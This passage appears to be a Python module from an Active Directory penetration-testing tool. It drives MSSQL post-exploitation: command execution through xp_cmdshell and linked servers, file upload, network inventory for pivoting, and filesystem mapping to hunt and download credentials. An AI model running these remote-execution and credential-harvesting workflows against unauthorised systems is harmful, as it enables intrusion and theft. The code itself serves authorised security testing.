"""CLI orchestration for MSSQL operations.

This module keeps interactive CLI concerns (printing, follow-up prompts) outside
of the giant `adscan.py`, while delegating execution logic to the service layer.
"""

from __future__ import annotations

from adscan_core import prompt_events as _prompt_events

from adscan_core.reporting.engagement_scope import NOT_EXECUTED_OUTSIDE_SCOPE
from adscan_core.scan_policy import settings as policy_settings

from adscan_internal.services.ledger_guard import ledger_or_warn

from collections.abc import Callable
from dataclasses import asdict, dataclass, replace
from datetime import datetime, timezone
import json
import os
import re
import subprocess
import time
from typing import Any, Protocol

from adscan_internal import (
    print_error,
    print_exception,
    print_info,
    print_info_debug,
    print_operation_header,
    print_success,
    print_warning,
    telemetry,
)
from adscan_internal.integrations.mssql import (
    ImpacketMSSQLBackend,
    XpCmdshellStatus,
    is_hash_authentication,
    parse_xp_cmdshell_enable_failure_reason,
    print_mssql_sweep_card,
)
from adscan_internal.integrations.mssql import queries as mssql_queries
from adscan_internal.cli.common import build_lab_event_fields
from adscan_internal.interaction import is_non_interactive
from adscan_internal.rich_output import mark_sensitive
from adscan_internal.services.environment_change_ledger import (
    CHANGE_CLASS_AUTO_REVERT,
)
from adscan_core.memory_guard import check_enclosing_stage
from adscan_core.output import confirm_ask
from adscan_internal.services.exploitation import ExploitationService
from adscan_internal.services.exploitation.remote_windows_execution import (
    RemoteWindowsAuth,
    RemoteWindowsExecutionService,
)
from adscan_internal.services.ai_backend_availability_service import (
    AIBackendAvailabilityService,
)
from adscan_internal.services.pivot_opportunity_service import (
    ensure_host_bound_workflow_target_viable,
)
from adscan_internal.services.pivot_reachability_candidate_service import (
    collect_pivot_reachability_candidates,
)
from adscan_internal.services.pivot_service import (
    is_pivoting_enabled,
    orchestrate_ligolo_pivot_tunnel,
)
from adscan_internal.services.post_pivot_followup_service import (
    PivotExecutionContext,
    maybe_offer_post_pivot_owned_followup,
    maybe_offer_post_pivot_trust_followup_from_targets,
    refresh_network_inventory_after_pivot,
    render_post_pivot_reachability_delta,
)
from adscan_internal.services.smb_sensitive_file_policy import (
    SMB_SENSITIVE_SCAN_PHASE_DOCUMENT_CREDENTIALS,
    SMB_SENSITIVE_SCAN_PHASE_TEXT_CREDENTIALS,
    get_production_sensitive_scan_phase_sequence,
    get_sensitive_file_extensions,
    get_sensitive_phase_definition,
    get_sensitive_phase_extensions,
)
from adscan_internal.services.mssql_review_coverage import (
    record_listing_state,
    run_post_auth_bounded,
)
from adscan_internal.services.windows_file_mapping_service import (
    BULK_SYSTEM_DIRECTORY_NAMES,
    WindowsFileMapEntry,
    WindowsFileMapLimits,
    WindowsFileMappingError,
    WindowsFileMappingService,
    WindowsPowerShellExecutionResult,
)
from adscan_internal.services.winrm_exclusion_policy import (
    get_winrm_excluded_directory_names,
    get_winrm_excluded_path_prefixes,
)
from adscan_internal.services.windows_sensitive_scan_policy_service import (
    WindowsSensitiveScanPolicyService,
)
from adscan_internal.services.windows_artifact_acquisition_service import (
    WindowsArtifactAcquisitionResult,
    WindowsArtifactAcquisitionService,
    format_fetch_path_preview,
    summarize_fetch_skip_reasons,
)
from adscan_internal.services.windows_sensitive_phase_execution_service import (
    WindowsSensitivePhaseExecutionService,
)
from adscan_internal.services.windows_ai_sensitive_analysis_service import (
    WindowsAISensitiveAnalysisService,
)
from adscan_internal.text_utils import strip_ansi_codes
from rich.markup import escape as rich_escape
from rich.prompt import Confirm
from rich.table import Table
from adscan_core.output._panels import print_panel
from adscan_core.theme import (
    BOX_ROUNDED as _BOX_ROUNDED,
    COLOR_AMBER as _COLOR_AMBER,
    COLOR_CRIMSON as _COLOR_CRIMSON,
    COLOR_MUTED as _COLOR_MUTED,
    COLOR_STEEL as _COLOR_STEEL,
)
from rich.text import Text as RichText


class MssqlShell(Protocol):
    """Minimal shell surface used by MSSQL CLI controller."""

    netexec_path: str | None
    myip: str | None
    domains_data: dict
    domains_dir: str
    current_workspace_dir: str | None

    def _get_lab_slug(self) -> str | None: ...

    def _get_service_executor(
        self,
    ) -> Callable[[str, int], subprocess.CompletedProcess[str]]: ...

    def run_command(
        self, command: str, *, timeout: int | None = None, **kwargs
    ) -> subprocess.CompletedProcess[str] | None: ...

    def ask_for_dump_host(
        self, domain: str, host: str, username: str, password: str, islocal: str
    ) -> None: ...

    def ask_for_mssql_impersonate(
        self, domain: str, host: str, username: str, password: str
    ) -> None: ...

    def mssql_steal_ntlmv2(
        self, domain: str, host: str, username: str, password: str, islocal: str
    ) -> None: ...

    def mssql_impersonate(
        self, domain: str, host: str, username: str, password: str
    ) -> None: ...

    def _get_workspace_cwd(self) -> str: ...


@dataclass(frozen=True, slots=True)
class MssqlExecutionPath:
    """Describe one MSSQL-backed remote execution path."""

    mode: str
    linked_server: str | None = None
    identity: str | None = None


def _execute_powershell_via_mssql(
    *,
    shell: MssqlShell,
    domain: str,
    host: str,
    username: str,
    password: str,
    execution_path: MssqlExecutionPath,
    script: str,
    operation_name: str | None = None,
) -> str:
    """Execute PowerShell over MSSQL command execution and return stdout."""
    remote_executor = RemoteWindowsExecutionService(shell)
    auth = RemoteWindowsAuth(
        domain=domain,
        host=host,
        username=username,
        secret=password,
        linked_server=execution_path.linked_server,
    )
    result = remote_executor.execute_powershell(
        auth,
        script,
        operation_name=operation_name or "mssql_powershell",
        preferred_transport="mssql",
        timeout=300,
    )
    if not result.success and not result.stdout:
        raise RuntimeError(
            result.error_message
            or result.stderr
            or "MSSQL PowerShell execution failed."
        )
    if result.stderr:
        _stderr_preview = str(result.stderr or "").strip()[:400]
        print_info_debug(
            f"[mssql] {operation_name or 'powershell'} stderr ({len(str(result.stderr or ''))} chars): "
            f"{_stderr_preview!r}"
        )
    return _normalize_mssql_powershell_stdout(str(result.stdout or ""))


def _normalize_mssql_powershell_stdout(stdout: str) -> str:
    """Normalize MSSQL PowerShell stdout by removing wrapper noise like ``NULL`` lines."""
    normalized_lines = [
        line.rstrip()
        for line in str(stdout or "").splitlines()
        if line.strip() and line.strip().upper() != "NULL"
    ]
    return "\n".join(normalized_lines).strip()


def _load_mssql_json_stdout(stdout: str) -> Any:
    """Decode one JSON payload from MSSQL PowerShell stdout with trailing wrapper lines removed.

    xp_cmdshell truncates each output row at 255 characters, which can split a long
    JSON string across multiple rows.  We therefore also attempt to parse the lines
    joined without any separator so that mid-string truncations are reconstructed.
    """
    normalized = _normalize_mssql_powershell_stdout(stdout)
    if not normalized:
        return {}
    lines = normalized.splitlines()
    # Fast path: single line or last line is a self-contained JSON object/array.
    for candidate in reversed(lines):
        stripped = candidate.strip()
        if stripped.startswith("{") or stripped.startswith("["):
            try:
                return json.loads(stripped)
            except json.JSONDecodeError:
                break  # truncated — fall through to concatenation attempt
    # xp_cmdshell may have split the JSON across 255-char rows; join without separator.
    concatenated = "".join(line.rstrip() for line in lines)
    if concatenated.startswith("{") or concatenated.startswith("["):
        return json.loads(concatenated)
    return json.loads(normalized)


def _build_mssql_windows_architecture_script() -> str:
    """Return a PowerShell script that detects remote Windows architecture."""
    from adscan_internal.cli.winrm import _build_winrm_windows_architecture_script

    return _build_winrm_windows_architecture_script()


def detect_mssql_windows_architecture(
    *,
    shell: MssqlShell,
    domain: str,
    host: str,
    username: str,
    password: str,
    execution_path: MssqlExecutionPath,
) -> str | None:
    """Detect remote Windows architecture through MSSQL command execution."""
    output = _execute_powershell_via_mssql(
        shell=shell,
        domain=domain,
        host=host,
        username=username,
        password=password,
        execution_path=execution_path,
        script=_build_mssql_windows_architecture_script(),
        operation_name="windows_architecture_detect",
    )
    payload = _load_mssql_json_stdout(output)
    if not isinstance(payload, dict):
        return None
    normalized_arch = str(payload.get("architecture") or "").strip().lower()
    if not normalized_arch or normalized_arch == "unknown":
        return None
    return normalized_arch


def mssql_upload(
    *,
    shell: MssqlShell,
    domain: str,
    host: str,
    username: str,
    password: str,
    execution_path: MssqlExecutionPath,
    local_path: str,
    remote_path: str,
) -> bool:
    """Upload a file to the remote host through MSSQL-backed execution."""
    remote_executor = RemoteWindowsExecutionService(shell)
    auth = RemoteWindowsAuth(
        domain=domain,
        host=host,
        username=username,
        secret=password,
        linked_server=execution_path.linked_server,
    )
    result = remote_executor.upload_file(
        auth,
        local_path=local_path,
        remote_path=remote_path,
        preferred_transport="mssql",
        timeout=300,
    )
    if not result.success:
        print_warning(
            f"MSSQL upload failed for {mark_sensitive(remote_path, 'path')}: "
            f"{mark_sensitive(result.error_message or 'unknown error', 'detail')}"
        )
        return False
    print_success(f"MSSQL upload completed: {mark_sensitive(remote_path, 'path')}")
    return True


def _build_mssql_network_inventory_script() -> str:
    """Return the shared pivot inventory script for MSSQL execution."""
    from adscan_internal.cli.winrm import _build_winrm_network_inventory_script

    return _build_winrm_network_inventory_script()


def _convert_subnet_mask_to_prefix_length(mask: str) -> int | None:
    """Convert one dotted IPv4 subnet mask into a prefix length."""
    octets = str(mask or "").strip().split(".")
    if len(octets) != 4 or any(not octet.isdigit() for octet in octets):
        return None
    return sum(bin(int(octet)).count("1") for octet in octets)


def _parse_mssql_ipconfig_interfaces(stdout: str) -> list[dict[str, Any]]:
    """Parse IPv4 interfaces from one ipconfig output."""
    interfaces: list[dict[str, Any]] = []
    current_interface = ""
    pending_ipv4: str | None = None
    for raw_line in str(stdout or "").splitlines():
        line = raw_line.rstrip()
        stripped = line.strip()
        if not stripped:
            continue
        if not raw_line.startswith((" ", "\t")) and stripped.endswith(":"):
            current_interface = stripped[:-1].strip()
            pending_ipv4 = None
            continue
        ip_match = re.search(
            r"IPv4 Address[^\:]*:\s*([0-9]+\.[0-9]+\.[0-9]+\.[0-9]+)", line
        )
        if ip_match:
            pending_ipv4 = ip_match.group(1)
            continue
        mask_match = re.search(
            r"Subnet Mask[^\:]*:\s*([0-9]+\.[0-9]+\.[0-9]+\.[0-9]+)", line
        )
        if pending_ipv4 and mask_match:
            prefix_length = _convert_subnet_mask_to_prefix_length(mask_match.group(1))
            if pending_ipv4 != "127.0.0.1" and not pending_ipv4.startswith("169.254."):
                interfaces.append(
                    {
                        "IPAddress": pending_ipv4,
                        "PrefixLength": prefix_length,
                        "InterfaceAlias": current_interface,
                    }
                )
            pending_ipv4 = None
    return interfaces


def _parse_mssql_route_print(
    stdout: str, interfaces: list[dict[str, Any]]
) -> list[dict[str, Any]]:
    """Parse IPv4 routes from one ``route print -4`` output."""
    interface_alias_by_ip = {
        str(entry.get("IPAddress") or "").strip(): str(
            entry.get("InterfaceAlias") or ""
        ).strip()
        for entry in interfaces
        if str(entry.get("IPAddress") or "").strip()
    }
    routes: list[dict[str, Any]] = []
    active_routes = False
    route_pattern = re.compile(
        r"^\s*([0-9]+\.[0-9]+\.[0-9]+\.[0-9]+)\s+"
        r"([0-9]+\.[0-9]+\.[0-9]+\.[0-9]+)\s+"
        r"(\S+)\s+"
        r"([0-9]+\.[0-9]+\.[0-9]+\.[0-9]+)\s+"
        r"([0-9]+)\s*$"
    )
    for line in str(stdout or "").splitlines():
        if re.match(r"^\s*Active Routes:\s*$", line):
            active_routes = True
            continue
        if not active_routes:
            continue
        if re.match(r"^\s*(Persistent Routes:|====)", line):
            break
        if re.match(
            r"^\s*Network Destination\s+Netmask\s+Gateway\s+Interface\s+Metric\s*$",
            line,
        ):
            continue
        match = route_pattern.match(line)
        if not match:
            continue
        destination, mask, gateway, interface_ip, metric_text = match.groups()
        prefix_length = _convert_subnet_mask_to_prefix_length(mask)
        if prefix_length is None:
            continue
        alias = interface_alias_by_ip.get(interface_ip) or interface_ip
        routes.append(
            {
                "DestinationPrefix": f"{destination}/{prefix_length}",
                "NextHop": gateway,
                "InterfaceAlias": alias,
                "RouteMetric": int(metric_text),
            }
        )
    return routes


def _collect_mssql_network_inventory(
    *,
    shell: MssqlShell,
    domain: str,
    host: str,
    username: str,
    password: str,
    execution_path: MssqlExecutionPath,
) -> dict[str, Any]:
    """Collect IPv4 interfaces/routes over MSSQL using short inline commands."""
    remote_executor = RemoteWindowsExecutionService(shell)
    auth = RemoteWindowsAuth(
        domain=domain,
        host=host,
        username=username,
        secret=password,
        linked_server=execution_path.linked_server,
    )
    ipconfig_result = remote_executor.execute_command(
        auth,
        "ipconfig",
        operation_name="pivot_ipconfig",
        preferred_transport="mssql",
        timeout=180,
    )
    if not ipconfig_result.success:
        raise RuntimeError(
            ipconfig_result.error_message or "MSSQL ipconfig execution failed."
        )
    route_result = remote_executor.execute_command(
        auth,
        "route print -4",
        operation_name="pivot_route_print",
        preferred_transport="mssql",
        timeout=180,
    )
    if not route_result.success:
        raise RuntimeError(
            route_result.error_message or "MSSQL route print execution failed."
        )
    interfaces = _parse_mssql_ipconfig_interfaces(ipconfig_result.stdout)
    routes = _parse_mssql_route_print(route_result.stdout, interfaces)
    return {
        "interfaces": interfaces,
        "routes": routes,
        "interface_source": "ipconfig",
        "route_source": "route print -4",
    }


def _build_mssql_pivot_probe_script(targets: list[Any]) -> str:
    """Return the shared pivot probe script for MSSQL execution."""
    from adscan_internal.cli.winrm import _build_winrm_pivot_probe_script

    return _build_winrm_pivot_probe_script(targets)


def _select_mssql_pivot_targets(
    *,
    payload: dict[str, Any] | None = None,
    candidate_entries: list[dict[str, Any]] | None = None,
    remote_interfaces: list[dict[str, Any]],
    remote_routes: list[dict[str, Any]],
    max_targets: int = 25,
) -> list[Any]:
    """Reuse the WinRM target selector for MSSQL-based pivot checks."""
    from adscan_internal.cli.winrm import _select_winrm_pivot_targets

    return _select_winrm_pivot_targets(
        payload=payload,
        candidate_entries=candidate_entries,
        remote_interfaces=remote_interfaces,
        remote_routes=remote_routes,
        max_targets=max_targets,
    )


def _persist_mssql_pivot_reachability_report(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    payload: dict[str, Any],
) -> str | None:
    """Persist one MSSQL pivot reachability report under the host workspace."""
    report_path = os.path.join(
        shell.current_workspace_dir or "",
        shell.domains_dir,
        domain,
        "mssql",
        f"{host}_pivot_reachability_report.json",
    )
    try:
        os.makedirs(os.path.dirname(report_path), exist_ok=True)
        with open(report_path, "w", encoding="utf-8") as handle:
            json.dump(payload, handle, indent=2, sort_keys=False)
            handle.write("\n")
    except OSError:
        return None
    return report_path


def _summarize_mssql_pivot_inventory(
    entries: list[dict[str, Any]],
    *,
    route_mode: bool = False,
) -> str:
    """Return a short debug summary for MSSQL pivot inventory entries."""
    from adscan_internal.cli.winrm import _summarize_winrm_pivot_inventory

    return _summarize_winrm_pivot_inventory(entries, route_mode=route_mode)


def _get_workspace_dir(shell: MssqlShell) -> str:
    """Return the active workspace directory for persisted MSSQL artifacts."""
    resolver = getattr(shell, "_get_workspace_cwd", None)
    if callable(resolver):
        return str(resolver())
    return str(getattr(shell, "current_workspace_dir", "") or os.getcwd())


def _is_ctf_domain_pwned(shell: MssqlShell, domain: str) -> bool:
    """Return whether the policy aims at domain compromise and the domain is pwned."""
    if not policy_settings.aims_at_domain_compromise(shell):
        return False
    domains_data = getattr(shell, "domains_data", None)
    if not isinstance(domains_data, dict):
        return False
    domain_record = domains_data.get(domain) or {}
    if not isinstance(domain_record, dict):
        return False
    return str(domain_record.get("auth", "") or "").strip().lower() == "pwned"


def _persist_mssql_linked_servers(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    linked_servers: list[str],
) -> str:
    """Persist linked-server findings for later cross-domain correlation."""
    workspace_dir = _get_workspace_dir(shell)
    output_dir = os.path.join(workspace_dir, shell.domains_dir, domain, "mssql")
    os.makedirs(output_dir, exist_ok=True)
    output_path = os.path.join(
        output_dir,
        f"linked_servers.{host}.{username}.json".replace("\\", "_").replace("/", "_"),
    )
    payload = {
        "domain": domain,
        "host": host,
        "username": username,
        "linked_servers": linked_servers,
    }
    with open(output_path, "w", encoding="utf-8") as handle:
        json.dump(payload, handle, indent=2, ensure_ascii=True)
    return output_path


def _fetch_mssql_phase_files(
    shell: MssqlShell,
    *,
    remote_executor: RemoteWindowsExecutionService,
    auth: RemoteWindowsAuth,
    selected_entries: list[WindowsFileMapEntry],
    loot_dir: str,
    content_review: Any = None,
) -> WindowsArtifactAcquisitionResult:
    """Fetch one MSSQL-backed phase using the shared acquisition service.

    With ``content_review`` each file is reviewed in memory and written only when
    kept (``services/remote_content_review``).
    """
    file_targets = [
        (
            entry.full_name,
            WindowsFileMappingService.build_local_relative_path(entry.full_name),
        )
        for entry in selected_entries
        if entry.full_name
    ]
    result = WindowsArtifactAcquisitionService().acquire_files(
        file_targets=file_targets,
        download_dir=loot_dir,
        environment=policy_settings.policy_environment(shell),
        file_fetcher=lambda remote_path, save_path: _download_mssql_target_bounded(
            remote_executor=remote_executor,
            auth=auth,
            remote_path=remote_path,
            local_path=save_path,
        ),
        content_review=content_review,
    )
    if result.per_file_failures:
        failure_summary = summarize_fetch_skip_reasons(list(result.per_file_failures))
        print_warning(
            "MSSQL per-file fetch skipped inaccessible files but continued: "
            f"downloaded={len(result.downloaded_files)} failed={len(list(result.per_file_failures))} "
            f"access_denied={failure_summary['access_denied']} "
            f"file_in_use={failure_summary['file_in_use']} "
            f"other={failure_summary['other']} "
            # Escape the literal '[' (\\[) and rich-escape the joined path
            # preview so a forward-slash / UNC fetch path is not parsed as a
            # Rich closing tag (MarkupError). Same pattern as scan_outcome_flow.
            f"preview=\\[{rich_escape(format_fetch_path_preview(items=list(result.per_file_failures)))}]"
        )
    return result


def _run_mssql_ai_sensitive_data_scan(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    entries: list[WindowsFileMapEntry],
    run_root_abs: str,
    execution_path: MssqlExecutionPath,
) -> dict[str, object]:
    """Run AI-assisted sensitive-data analysis over a cached MSSQL manifest."""
    from adscan_internal.cli.smb import (
        _handle_prioritized_findings_actions,
        _render_file_credentials_table,
    )

    remote_executor = RemoteWindowsExecutionService(shell)
    auth = RemoteWindowsAuth(
        domain=domain,
        host=host,
        username=username,
        secret=password,
        linked_server=execution_path.linked_server,
    )
    return (
        WindowsAISensitiveAnalysisService()
        .execute(
            shell,
            domain=domain,
            host=host,
            username=username,
            entries=entries,
            run_root_abs=run_root_abs,
            workflow_label="MSSQL",
            source_share="mssql",
            artifact_transport_folder="mssql",
            select_scope=lambda current_shell: (
                WindowsSensitiveScanPolicyService().select_ai_triage_scope(
                    shell=current_shell
                )
            ),
            should_inspect_prioritized_files=lambda current_shell: (
                WindowsSensitiveScanPolicyService().should_inspect_ai_prioritized_files(
                    shell=current_shell,
                    workflow_label="MSSQL",
                )
            ),
            should_continue_after_findings=lambda current_shell, current_domain: (
                WindowsSensitiveScanPolicyService().should_continue_after_ai_findings(
                    shell=current_shell,
                    domain=current_domain,
                    workflow_label="MSSQL",
                    skip_for_pwned_ctf=_is_ctf_domain_pwned(
                        current_shell, current_domain
                    ),
                )
            ),
            skip_for_pwned_ctf=_is_ctf_domain_pwned,
            fetch_selected_entries=lambda selected_entries, loot_dir: (
                _fetch_mssql_phase_files(
                    shell,
                    remote_executor=remote_executor,
                    auth=auth,
                    selected_entries=selected_entries,
                    loot_dir=loot_dir,
                )
            ),
            render_findings_table=lambda current_shell, candidate, findings, source_label: (
                _render_file_credentials_table(
                    current_shell,
                    candidate=candidate,
                    findings=findings,
                    source_label=source_label,
                )
            ),
            handle_findings_actions=_handle_prioritized_findings_actions,
        )
        .to_dict()
    )


class MssqlContentReader:
    """The in-memory review's reader over one MSSQL connection (``services/remote_content_review``).

    Reads go through ``OPENROWSET(BULK ..., SINGLE_BLOB)``: a whole file only when
    its length fits the caller's limit, a span through ``SUBSTRING``.
    """

    supports_ranges = True

    def __init__(
        self,
        remote_executor: RemoteWindowsExecutionService,
        auth: RemoteWindowsAuth,
        *,
        read_first: Callable[[str], bytes | None] | None = None,
    ) -> None:
        self._remote_executor = remote_executor
        self._auth = auth
        #: Another source tried first for a whole file (the web root of a host).
        self._read_first = read_first

    def read_bytes(self, remote_path: str, *, max_bytes: int) -> bytes:
        from adscan_internal.services.remote_content_review import RemoteFileTooLarge  # noqa: PLC0415

        if self._read_first is not None:
            content = self._read_first(remote_path)
            if content is not None:
                if len(content) > max_bytes:
                    raise RemoteFileTooLarge(
                        f"remote file is {len(content)} bytes, above the {max_bytes} bytes read in memory"
                    )
                return content
        data, file_length, error = self._remote_executor.read_file_span_mssql(
            self._auth, remote_path=remote_path, max_bytes=max_bytes
        )
        if error:
            raise RuntimeError(error)
        if data is None:
            if file_length is not None and file_length > max_bytes:
                raise RemoteFileTooLarge(f"remote file is {file_length} bytes, above the {max_bytes} bytes read in memory")
            raise RuntimeError("MSSQL read returned no content.")
        return data

    def read_range(self, remote_path: str, offset: int, length: int) -> bytes:
        data, _file_length, error = self._remote_executor.read_file_span_mssql(
            self._auth, remote_path=remote_path, offset=offset, length=length
        )
        if error or data is None:
            raise RuntimeError(error or "MSSQL ranged read returned no content.")
        return data


class MssqlBackendContentReader:
    """The in-memory review's reader over one ``ImpacketMSSQLBackend`` (OPENROWSET BULK)."""

    supports_ranges = True

    def __init__(
        self,
        backend: Any,
        *,
        domain: str,
        username: str,
        secret: str,
        linked_server: str | None,
    ) -> None:
        self._backend = backend
        self._domain = domain
        self._username = username
        self._secret = secret
        self._linked_server = linked_server

    def _span(self, remote_path: str, offset: int, length: int | None, max_bytes: int | None):
        return self._backend.read_file_span(
            domain=self._domain,
            username=self._username,
            secret=self._secret,
            remote_path=remote_path,
            offset=offset,
            length=length,
            max_bytes=max_bytes,
            linked_server=self._linked_server,
            timeout=300,
        )

    def read_bytes(self, remote_path: str, *, max_bytes: int) -> bytes:
        from adscan_internal.services.remote_content_review import RemoteFileTooLarge  # noqa: PLC0415

        data, file_length, error = self._span(remote_path, 0, None, max_bytes)
        if error:
            raise RuntimeError(error)
        if data is None:
            if file_length is not None and file_length > max_bytes:
                raise RemoteFileTooLarge(
                    f"remote file is {file_length} bytes, above the {max_bytes} bytes read in memory"
                )
            raise RuntimeError("OPENROWSET(BULK) read returned no content.")
        return data

    def read_range(self, remote_path: str, offset: int, length: int) -> bytes:
        data, _file_length, error = self._span(remote_path, offset, length, None)
        if error or data is None:
            raise RuntimeError(error or "OPENROWSET(BULK) ranged read returned no content.")
        return data


def _mssql_content_review(
    *,
    phase: str,
    loot_dir: str,
    remote_executor: RemoteWindowsExecutionService,
    auth: RemoteWindowsAuth,
    entries: list[Any],
    read_first: Callable[[str], bytes | None] | None = None,
) -> Any:
    """The in-memory review of an MSSQL credential phase, or ``None`` to download first.

    ``None`` when the native connection is not available: the fallback transport
    returns a file only whole, through a command's output.
    """
    from adscan_internal.services.remote_content_review import build_remote_content_review  # noqa: PLC0415

    try:
        if not remote_executor.mssql_native_reads_available(auth):
            return None
    except Exception as exc:  # noqa: BLE001 - the classic download stays available
        telemetry.capture_exception(exc)
        print_exception(exception=exc)
        return None
    return build_remote_content_review(
        phase=phase,
        loot_dir=loot_dir,
        reader=MssqlContentReader(remote_executor, auth, read_first=read_first),
        entries=entries,
    )


def _download_mssql_target_bounded(**kwargs: Any) -> Any:
    """Fetch one file, after asking the enclosing memory stage whether to go on."""
    check_enclosing_stage()
    return _download_mssql_target(**kwargs)


def _download_mssql_target(
    *,
    remote_executor: RemoteWindowsExecutionService,
    auth: RemoteWindowsAuth,
    remote_path: str,
    local_path: str,
) -> str:
    """Download one remote file via MSSQL or raise a descriptive error."""
    result = remote_executor.download_file(
        auth,
        remote_path=remote_path,
        local_path=local_path,
        preferred_transport="mssql",
        timeout=300,
    )
    if not result.success:
        raise RuntimeError(result.error_message or "MSSQL file download failed.")
    return str(result.local_path or local_path)


#: Bounds of the file listing read through ``xp_cmdshell`` (see
#: :class:`WindowsFileMapLimits` for why each value is what it is).
MSSQL_FILE_MAP_LIMITS = WindowsFileMapLimits()


def _mssql_file_review_extensions(mode: str) -> tuple[str, ...]:
    """The extensions the file listing keeps on the server, for one review mode.

    The deterministic review reads only the extensions of its phases and the
    virtual-machine disk and memory images, so the listing asks the server for
    those alone (a file matches on any of its dot-separated suffixes, so a
    ``.xml.bak`` is kept). The AI review triages every file name: no filter.
    """
    from adscan_internal.services.windows_file_review_scope import (  # noqa: PLC0415
        review_listing_extensions,
    )

    return review_listing_extensions(mode)


def _run_mssql_filesystem_mapping(
    shell: MssqlShell,
    *,
    domain: str,
    host: str,
    username: str,
    password: str,
    execution_path: MssqlExecutionPath,
) -> dict[str, object]:
    """Generate a deterministic filesystem manifest and run shared local analysis via MSSQL."""
    availability = AIBackendAvailabilityService().get_availability()
    mode = WindowsSensitiveScanPolicyService().select_analysis_mode(
        shell=shell,
        ai_configured=availability.configured,
        workflow_label="MSSQL",
    )
    if mode == "skip":
        print_info("MSSQL sensitive-data analysis skipped by user.")
        return {"completed": False, "skipped": True}

    workspace_dir = _get_workspace_dir(shell)
    cache_key = WindowsFileMappingService.build_cache_key(
        host=host,
        username=username,
        root_strategy=execution_path.mode,
    )
    output_path = os.path.join(
        workspace_dir,
        shell.domains_dir,
        domain,
        "mssql",
        "sensitive",
        cache_key,
        "file_tree_map.json",
    )
    os.makedirs(os.path.dirname(output_path), exist_ok=True)

    remote_executor = RemoteWindowsExecutionService(shell)
    auth = RemoteWindowsAuth(
        domain=domain,
        host=host,
        username=username,
        secret=password,
        linked_server=execution_path.linked_server,
    )
    mapping_service = WindowsFileMappingService()

    # ── Mapping cache check ───────────────────────────────────────────────────
    from adscan_internal.services.windows_loot_cache_service import (
        try_use_mapping_cache,
    )

    review_extensions = _mssql_file_review_extensions(mode)

    def _mssql_loader() -> "tuple[int, dict] | None":
        data = mapping_service.load_file_map(input_path=output_path)
        entries = list(data.get("entries") or [])
        if not entries:
            return None
        # A map listed with an extension filter serves only a review that reads
        # no extension outside it (the AI review reads every file).
        cached_extensions = set(
            (data.get("listing") or {}).get("included_extensions") or ()
        )
        if cached_extensions and (
            not review_extensions or not set(review_extensions) <= cached_extensions
        ):
            return None
        return len(entries), data

    mapping_result: dict[str, object] | None = try_use_mapping_cache(
        shell,
        manifest_path=output_path,
        transport_label="MSSQL",
        loader=_mssql_loader,
    )
    if mapping_result is not None:
        print_info(
            "Using cached MSSQL filesystem mapping from "
            f"{mark_sensitive(output_path, 'path')} "
            f"({len(list(mapping_result.get('entries') or []))} file entries)."
        )

    if mapping_result is None:

        def _executor(script: str) -> WindowsPowerShellExecutionResult:
            result = remote_executor.execute_powershell(
                auth,
                script,
                operation_name="mssql_sensitive_file_map",
                preferred_transport="mssql",
                timeout=300,
            )
            return WindowsPowerShellExecutionResult(
                stdout=result.stdout,
                stderr=result.stderr or (result.error_message or ""),
                had_errors=not result.success,
            )

        started_at = time.perf_counter()
        try:
            # Every reply of this transport is held in memory whole, so the
            # listing is read in bounded replies. The whole tree is still
            # walked: only the WinRM noise folders are left out, never a path
            # allowlist. Volume is cut by what a file IS (an extension filter
            # applied on the server), with a cap per reply and a total. Past
            # the total it stops and the gap is declared below.
            mapping_result = mapping_service.generate_bounded_file_map(
                command_executor=_executor,
                output_path=output_path,
                limits=MSSQL_FILE_MAP_LIMITS,
                excluded_path_prefixes=get_winrm_excluded_path_prefixes(),
                excluded_directory_names=get_winrm_excluded_directory_names(),
                included_extensions=review_extensions,
                # Order only: every directory is walked, the operating system's
                # and vendors' last, so a custom location is read first.
                deferred_directory_names=BULK_SYSTEM_DIRECTORY_NAMES,
                metadata={
                    "transport": "mssql",
                    "execution_mode": execution_path.mode,
                    "linked_server": execution_path.linked_server,
                    "identity": execution_path.identity,
                },
                on_query=check_enclosing_stage,
            )
        except WindowsFileMappingError as exc:
            telemetry.capture_exception(exc)
            print_exception(exception=exc)
            print_error(f"MSSQL filesystem mapping failed: {exc}")
            return {"completed": False, "error": str(exc)}

        duration = time.perf_counter() - started_at
        print_success(
            "Deterministic MSSQL filesystem mapping prepared at "
            f"{mark_sensitive(output_path, 'path')} with "
            f"{len(list(mapping_result.get('entries') or []))} file entries "
            f"in {duration:.2f}s."
        )

    listing_complete = record_listing_state(
        shell,
        domain=domain,
        host=host,
        manifest_path=output_path,
        listing=(mapping_result or {}).get("listing"),
    )
    entries: list[object] = list((mapping_result or {}).get("entries") or [])
    run_root_abs = os.path.join(os.path.dirname(output_path), "phases")
    os.makedirs(run_root_abs, exist_ok=True)
    if mode == "ai":
        return _run_mssql_ai_sensitive_data_scan(
            shell,
            domain=domain,
            host=host,
            username=username,
            password=password,
            entries=entries,
            run_root_abs=run_root_abs,
            execution_path=execution_path,
        )
    from adscan_internal.services.smb_sensitive_phase_orchestration_service import (
        select_sensitive_scan_phases,
    )

    selected_phases = select_sensitive_scan_phases(
        shell, domain=domain, transport_label="MSSQL"
    )
    if not selected_phases:
        print_info("No MSSQL credential-hunt phases selected — skipping analysis.")
        return {
            "completed": True,
            "output_path": output_path,
            "entry_count": len(entries),
            "listing_complete": listing_complete,
            "phases_run": [],
        }

    phase_sequence = get_production_sensitive_scan_phase_sequence()
    results: list[dict[str, object]] = []
    auth_for_fetch = RemoteWindowsAuth(
        domain=domain,
        host=host,
        username=username,
        secret=password,
        linked_server=execution_path.linked_server,
    )

    def _run_phase(phase: str) -> dict[str, object]:
        phase_definition = get_sensitive_phase_definition(phase)
        phase_label = str(phase_definition.get("label", phase) or phase)
        if phase in {
            SMB_SENSITIVE_SCAN_PHASE_TEXT_CREDENTIALS,
            SMB_SENSITIVE_SCAN_PHASE_DOCUMENT_CREDENTIALS,
        }:
            phase_extensions = get_sensitive_file_extensions(
                str(phase_definition.get("profile", ""))
            )
        else:
            phase_extensions = get_sensitive_phase_extensions(phase)
        selected_entries = WindowsFileMappingService.select_entries_by_extensions(
            entries=entries,
            extensions=phase_extensions,
        )
        phase_root_abs = os.path.join(run_root_abs, phase)
        loot_dir = os.path.join(phase_root_abs, "loot")
        loot_meta_path = os.path.join(phase_root_abs, "loot_meta.json")
        os.makedirs(loot_dir, exist_ok=True)
        print_info(
